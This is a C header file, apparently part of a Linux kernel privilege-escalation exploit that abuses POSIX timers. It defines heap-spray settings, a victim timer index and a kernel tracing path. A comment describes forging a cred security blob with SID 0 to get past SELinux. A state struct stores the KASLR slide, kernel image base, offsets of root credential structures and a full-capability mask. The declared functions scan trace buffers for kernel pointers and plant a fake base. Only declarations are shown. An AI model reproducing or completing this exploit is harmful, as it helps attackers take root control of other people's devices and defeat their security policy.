#ifndef LSPRIVILEGE_POSIX_TIMER_INTERNAL_H
#define LSPRIVILEGE_POSIX_TIMER_INTERNAL_H

#include <stddef.h>
#include <stdatomic.h>
#include <time.h>

#include "route/posix_timer_core.h"

#define TR "/sys/kernel/tracing"
#define CPU_TRIG 2
#define NTIMERS 4096
#define VICTIM_IDX 2048
#define PREFILL_TIMERS 4096
#define VMA_COUNT 50000
#define HELPER_STACK (1 << 20)
#define LOCKERS 3
#define PAGE 4096UL
#define SOCKBUF 8192

/* cred_jar: sizeof(struct cred) and the kmem_cache_alloc bytes_alloc. */

#define SELINUX_BLOB_OFF 0x0ULL
/* SECSID_NULL: fake cred security blob carries SID 0.  The kernel SID (1)
 * cannot write the report pipe under enforcing; test whether unlabeled SID 0
 * bypasses the AVC check without a global selinux_state write. */
#define SELINUX_SID_KERNEL 1U

#define CHILD_HELLO 0x52445931
#define CHILD_MAGIC 0x50474552
#define CHILD_WAKE_MAGIC 0x4b535531ULL

#define SPRAY_THREADS 8
#define SPRAY_SOCKS 2048
#define SPRAY_PRE 2000
#define SPRAY_POST 10000

/* Runtime device facts; the route/backend fills these from the profile. */
struct ptimer_state
{
    unsigned long long timer_site_low21;
    unsigned long long site_static;
    int setup_done;
    unsigned int timer_alloc_size;
    unsigned int cred_req_size;
    unsigned int cred_alloc_size;
    unsigned int task_alloc_size;
    unsigned long long copy_process_low21;
    unsigned long long cfg_slide;
    unsigned long long image_base;
    unsigned long long root_user_off;
    unsigned long long init_user_ns_off;
    unsigned long long init_ucounts_off;
    unsigned long long init_groups_off;
    unsigned long long fullcap;
    unsigned char *raw;
    unsigned long long last_plant;

    _Atomic int go, stop, locker_started, locker_cpu;
    _Atomic int exec_tid, target_tgid;
    void *frag_base;
    size_t frag_len;
    int ready_w, ack_r, tid_w;
    int timer_go_r, timer_go_w;
    int cpu;
    unsigned long long base;
    unsigned long long slide;
    int held;
    unsigned t_page_alloc, t_page_free;
    timer_t *prefill;

    _Atomic int burst, burst2, stop_spray;
    int pool[SPRAY_SOCKS][2];
    int pool_n;
    int rawfd[8];
    _Atomic int spray_tids[SPRAY_THREADS];
};

struct ptimer_state *ptimer_state(void);

void ptimer_slab_usage(const char *tag);
void ptimer_logf(const char *fmt, ...);
void ptimer_pin(int cpu);
unsigned ptimer_u32(const unsigned char *b, size_t o);
unsigned long long ptimer_u64(const unsigned char *b, size_t o);
void ptimer_trace_start(void);
void ptimer_trace_stop(void);
long ptimer_read_cpu(int cpu, unsigned char *buf, size_t cap);
int ptimer_is_kernel_ptr(unsigned long long v);
int ptimer_scan_timer_allocs(const unsigned char *b, size_t n, int pid,
                             unsigned long long *out, int max,
                             unsigned long long *first_site);
int ptimer_scan_page_free(const unsigned char *b, size_t n,
                          unsigned long long pfn);
unsigned long long ptimer_plant_base(const unsigned char *b, size_t n, int pid,
                                     const unsigned long long *ptrs, int nrec,
                                     int *out_slabs, int *out_pfns);
long ptimer_read_fd(int fd, unsigned char *buf, size_t cap);
int ptimer_scan_page_alloc_ours(const unsigned char *b, size_t n,
                                unsigned long long pfn);
void ptimer_apply_config(const struct ptimer_config *config);

#endif
